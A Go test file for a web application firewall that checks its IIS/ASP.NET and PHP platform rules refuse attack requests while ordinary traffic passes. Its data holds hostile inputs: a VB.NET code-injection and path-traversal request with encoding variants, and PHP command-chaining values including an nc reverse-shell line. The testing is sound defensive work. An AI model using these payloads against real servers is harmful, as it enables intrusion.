// Copyright 2026 Under Protection
// SPDX-License-Identifier: AGPL-3.0-only

package waf

// Platform rules: BK-WAF47..49, ST-723.

import (
	"context"
	"strings"
	"testing"

	extprocv3 "github.com/envoyproxy/go-control-plane/envoy/service/ext_proc/v3"
	"google.golang.org/grpc/metadata"
)

// Platform rules (BK-WAF47..49): an application marked iis-aspnet gets refusals that hold in enforce whatever the
// mode of the CRS engine, so the NemesIIS request (CVE-2026-142748) never reaches it, with no gate on the route and
// the WAF still in monitor. Nothing changes for an application without the mark.

const (
	nmLS = "%E2%80%A8"
	nmLQ = "%E2%80%9C"
	nmRQ = "%E2%80%9D"
)

// nemesiisLines are VB.NET lines that close the #ExternalSource of the generated page; they only write a marker.
var nemesiisLines = strings.Join([]string{
	":" + nmRQ + ",1)", "%23If%20P=0", "End%20Sub", "Shared%20Sub%20New",
	"Dim%20r=HttpContext.Current.Response", "r.Write(" + nmLQ + "LAB" + nmRQ + ")", "r.End", "End%20Sub",
	"Sub%20R(__ctrl)", "%23Const%20P=1", "%23EndIf", "'",
}, nmLS)

const winsxs = "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4"

// nemesiisPublic is the published request: cookieless token, the lines, "/.../" traversal to a WinSxS page and
// backslash dot segments after it.
var nemesiisPublic = "/(X(A))/" + nemesiisLines + strings.Repeat("/...", 8) + "/Windows/WinSxS/" + winsxs +
	"/default.aspx/" + strings.Repeat("s", 42) + "/..?" + strings.Repeat(`\..`, 14) + "?x"

// nemesiisVariants carry the payload without "/.../" and without "\..", the shape the CRS lets through, and other
// spellings of the characters that end a VB.NET string or line.
var nemesiisVariants = map[string]string{
	"no traversal":         "/(X(A))/" + nemesiisLines + "/default.aspx",
	"line separator only":  "/(S(abc))/a" + nmLS + "Shared%20Sub%20New/default.aspx",
	"paragraph separator":  "/(S(abc))/a%E2%80%A9b/default.aspx",
	"next line":            "/a%C2%85b/default.aspx",
	"right quote":          "/(S(abc))/a" + nmRQ + ",1)/default.aspx",
	"left quote":           "/a" + nmLQ + "b.aspx",
	"fullwidth quote":      "/a%EF%BC%82b.aspx",
	"double encoded":       "/(X(A))/a%25E2%2580%25A8b/default.aspx",
	"lowercase hex":        "/(X(A))/a%e2%80%a8b/default.aspx",
	"carriage return":      "/a%0D%0AShared%20Sub%20New/default.aspx",
	"three dots segment":   "/(X(A))/x/.../Windows/WinSxS/" + winsxs + "/default.aspx",
	"dots and spaces":      "/(X(A))/x/..%20/Windows/default.aspx",
	"backslash three dots": "/(X(A))/x%5C...%5CWindows/default.aspx",
	"percent-u separator":  "/(X(A))/a%u2028Shared%20Sub%20New/default.aspx",
	"percent-u quote":      "/a%U201Cb.aspx",
	"encoded percent-u":    "/a%25u201db.aspx",
}

// aspnetLegit are ordinary requests to an ASP.NET site, cookieless sessions included: they pass.
var aspnetLegit = []string{
	"/(S(lit3py55t21z5v55vlm25s55))/default.aspx",
	"/app/(X(1)S(abcdefghijklmnopqrstuvwx))/Pedido.aspx?id=3",
	"/(A(aBcD_eFg-123)S(lit3py55t21z5v55vlm25s55)F(xyz))/Conta/Extrato.aspx",
	"/busca.aspx?q=%E2%80%9Cfrase%20exata%E2%80%9D",
	"/WebResource.axd?d=abc123&t=638000000000000000",
	"/arquivos/relatorio.v2.pdf",
	"/docs/(rascunho)/a.aspx",
	"/menu/item%20u2028.aspx",
	"/arquivo..pdf",
}

func newPlatformInspector(t *testing.T, m Mode) (*Inspector, *logSink) {
	t.Helper()
	sink := &logSink{}
	in, err := NewInspector(Default(m), sink)
	if err != nil {
		t.Fatal(err)
	}
	return in, sink
}

func onPlatform(r Request, p string) Request { r.Platform = p; return r }

func TestIISPlatformRefusesNemesiisWithTheWAFInMonitor(t *testing.T) {
	in, sink := newPlatformInspector(t, ModeMonitor)
	paths := map[string]string{"public": nemesiisPublic}
	for k, v := range nemesiisVariants {
		paths[k] = v
	}
	for name, p := range paths {
		v := in.Inspect(onPlatform(get(p), PlatformIISASPNet))
		// CR e LF no caminho já são recusados antes, com 400, pela recusa fixa de byte de controle (BK-WAF67).
		if strings.Contains(p, "%0D") && v.Block && v.Status == 400 && v.Rule == RuleControlByte {
			continue
		}
		if !v.Block || v.Status != 403 {
			t.Errorf("%s: iis-aspnet in monitor must refuse: %+v", name, v)
			continue
		}
		if v.Rule != RuleVBBreakout && v.Rule != RuleLegacyDots && v.Rule != RuleVBBreakoutU {
			t.Errorf("%s: refused by rule %d, want a platform rule", name, v.Rule)
		}
	}
	if !strings.Contains(sink.all(), "possessio-platform platform=iis-aspnet mode=enforce") {
		t.Fatalf("platform refusal not logged with its own prefix:\n%s", sink.all())
	}
	if strings.Contains(sink.all(), "Shared") || strings.Contains(sink.all(), "WinSxS/"+winsxs+"/default.aspx/sss") {
		// the path is cut at 256 bytes like every WAF line; the point is no query and no rule message
		t.Log("path prefix logged as in the other WAF lines")
	}
}

func TestIISPlatformRefusesInEnforceToo(t *testing.T) {
	in, _ := newPlatformInspector(t, ModeEnforce)
	if v := in.Inspect(onPlatform(get(nemesiisVariants["no traversal"]), PlatformIISASPNet)); !v.Block {
		t.Fatalf("iis-aspnet in enforce must refuse: %+v", v)
	}
}

func TestAppWithoutPlatformOnlyLogsInMonitor(t *testing.T) {
	in, sink := newPlatformInspector(t, ModeMonitor)
	for _, p := range []string{nemesiisPublic, nemesiisVariants["no traversal"]} {
		if v := in.Inspect(get(p)); v.Block {
			t.Fatalf("an application without the mark must not be refused in monitor: %+v", v)
		}
	}
	if strings.Contains(sink.all(), "possessio-platform") {
		t.Fatalf("platform rules ran for an application without the mark:\n%s", sink.all())
	}
}

func TestPlatformComesOnlyFromTheEdgeNotFromTheClient(t *testing.T) {
	in, _ := newPlatformInspector(t, ModeMonitor)
	r := get(nemesiisVariants["no traversal"], [2]string{"x-possessio-platform", PlatformIISASPNet})
	if v := in.Inspect(r); v.Block {
		t.Fatalf("a client header must not select platform rules: %+v", v)
	}
	if v := in.Inspect(onPlatform(get(nemesiisVariants["no traversal"]), "iis-classic")); v.Block {
		t.Fatalf("an unknown platform adds nothing: %+v", v)
	}
}

func TestIISPlatformLetsOrdinaryASPNetThrough(t *testing.T) {
	for _, m := range []Mode{ModeMonitor, ModeEnforce} {
		in, sink := newPlatformInspector(t, m)
		for _, p := range aspnetLegit {
			if v := in.Inspect(onPlatform(get(p), PlatformIISASPNet)); v.Block || v.WouldBlock {
				t.Errorf("%s %s: legitimate ASP.NET request refused: %+v", m, p, v)
			}
		}
		if strings.Contains(sink.all(), "possessio-platform") {
			t.Errorf("%s: platform rule matched legitimate traffic:\n%s", m, sink.all())
		}
	}
}

func TestPlatformRulesAreLocalAndOnlyRefuse(t *testing.T) {
	for _, d := range append(append([]string{}, platformRules[PlatformIISASPNet]...), platformRules[PlatformPHP]...) {
		if !strings.Contains(d, ",deny,status:403,") || strings.Contains(d, "allow") || strings.Contains(d, "ctl:") {
			t.Fatalf("platform rule must only refuse: %s", d)
		}
		if !strings.Contains(d, "id:1804") {
			t.Fatalf("platform rule id outside 18040..18049: %s", d)
		}
	}
}

func TestExtProcTakesThePlatformFromStreamMetadata(t *testing.T) {
	in, _ := newPlatformInspector(t, ModeMonitor)
	c := client(t, NewExtProc(in))
	send := func(ctx context.Context) *extprocv3.ProcessingResponse {
		st, err := c.Process(ctx)
		if err != nil {
			t.Fatal(err)
		}
		_ = st.Send(&extprocv3.ProcessingRequest{Request: &extprocv3.ProcessingRequest_RequestHeaders{
			RequestHeaders: &extprocv3.HttpHeaders{Headers: hdrs("GET", nemesiisVariants["no traversal"]), EndOfStream: true}}})
		r, err := st.Recv()
		if err != nil {
			t.Fatal(err)
		}
		return r
	}
	ctx := metadata.AppendToOutgoingContext(context.Background(), PlatformMetadataKey, PlatformIISASPNet)
	if r := send(ctx); r.GetImmediateResponse().GetStatus().GetCode() != 403 {
		t.Fatalf("stream marked iis-aspnet must get 403 in monitor: %v", r)
	}
	if r := send(context.Background()); r.GetRequestHeaders() == nil {
		t.Fatalf("stream without the mark continues in monitor: %v", r)
	}
}

// ---- php (BK-WAF51, CWE-78): encadeamento de comando que o CRS em paranoia 1 deixa passar ----

// phpChained são valores que fecham o comando do legado e começam outro. O CRS em paranoia 1 só conhece comandos de
// quatro letras ou mais sem evasão; ";id" e "&&id" passaram na bateria de legados.
var phpChained = map[string]string{
	"semicolon id":        "ip=127.0.0.1;id&Submit=Submit",
	"and-and id":          "ip=127.0.0.1%26%26id&Submit=Submit",
	"single and id":       "ip=127.0.0.1%26id&Submit=Submit",
	"pipe w":              "ip=127.0.0.1|w&Submit=Submit",
	"or-or ps":            "ip=x||ps&Submit=Submit",
	"newline id":          "ip=127.0.0.1%0Aid&Submit=Submit",
	"subshell id":         "ip=127.0.0.1%24(id)&Submit=Submit",
	"backtick id":         "ip=127.0.0.1%60id%60&Submit=Submit",
	"space before":        "ip=127.0.0.1%20;%20%20id&Submit=Submit",
	"ifs evasion":         "ip=127.0.0.1;%24{IFS}id&Submit=Submit",
	"absolute path":       "ip=127.0.0.1;/usr/bin/id&Submit=Submit",
	"env with args":       "ip=1;env%20-i&Submit=Submit",
	"nc reverse":          "ip=1;nc%20-e%20/bin/sh%2010.0.0.1%204444&Submit=Submit",
	"uppercase separator": "ip=1;ID&Submit=Submit",
}

// phpLegit são formulários comuns: texto livre com ponto e vírgula, "&" e palavras que são nomes de comando.
var phpLegit = []string{
	"ip=127.0.0.1&Submit=Submit",
	"q=id&page=2",
	"q=ps%20vita",
	"comment=Bom%20dia;%20o%20id%20do%20pedido%20%C3%A9%2042",
	"name=Tom%20%26%20Jerry",
	"title=AT%26T%20w%20plan",
	"sort=id;desc",
	"q=rock%20%26%20roll",
	"note=a%7Cb%20table",
	"desc=cat%20food%20and%20dog%20food",
}

func TestPHPPlatformRefusesCommandChainingWithTheWAFInMonitor(t *testing.T) {
	in, sink := newPlatformInspector(t, ModeMonitor)
	for name, b := range phpChained {
		v := in.Inspect(onPlatform(post("/vulnerabilities/exec/", "application/x-www-form-urlencoded", b), PlatformPHP))
		if !v.Block || v.Rule != RuleShellChain {
			t.Errorf("%s: php in monitor must refuse with %d: %+v", name, RuleShellChain, v)
		}
	}
	if v := in.Inspect(onPlatform(get("/vulnerabilities/exec/?ip=127.0.0.1;id"), PlatformPHP)); !v.Block {
		t.Errorf("query string too: %+v", v)
	}
	if !strings.Contains(sink.all(), "possessio-platform platform=php mode=enforce") {
		t.Fatalf("platform refusal not logged:\n%s", sink.all())
	}
	if strings.Contains(sink.all(), "127.0.0.1") {
		t.Fatalf("request value in the log:\n%s", sink.all())
	}
}

func TestPHPPlatformLetsOrdinaryFormsThrough(t *testing.T) {
	in, sink := newPlatformInspector(t, ModeMonitor)
	for _, b := range phpLegit {
		if v := in.Inspect(onPlatform(post("/form.php", "application/x-www-form-urlencoded", b), PlatformPHP)); v.Block {
			t.Errorf("%s: legitimate form refused: %+v", b, v)
		}
	}
	if strings.Contains(sink.all(), "possessio-platform") {
		t.Fatalf("platform rule matched legitimate traffic:\n%s", sink.all())
	}
}

func TestPHPRulesDoNotReachOtherPlatforms(t *testing.T) {
	in, _ := newPlatformInspector(t, ModeMonitor)
	r := post("/vulnerabilities/exec/", "application/x-www-form-urlencoded", phpChained["semicolon id"])
	for _, p := range []string{"", PlatformIISASPNet} {
		if v := in.Inspect(onPlatform(r, p)); v.Block {
			t.Fatalf("platform %q got the php rule: %+v", p, v)
		}
	}
}
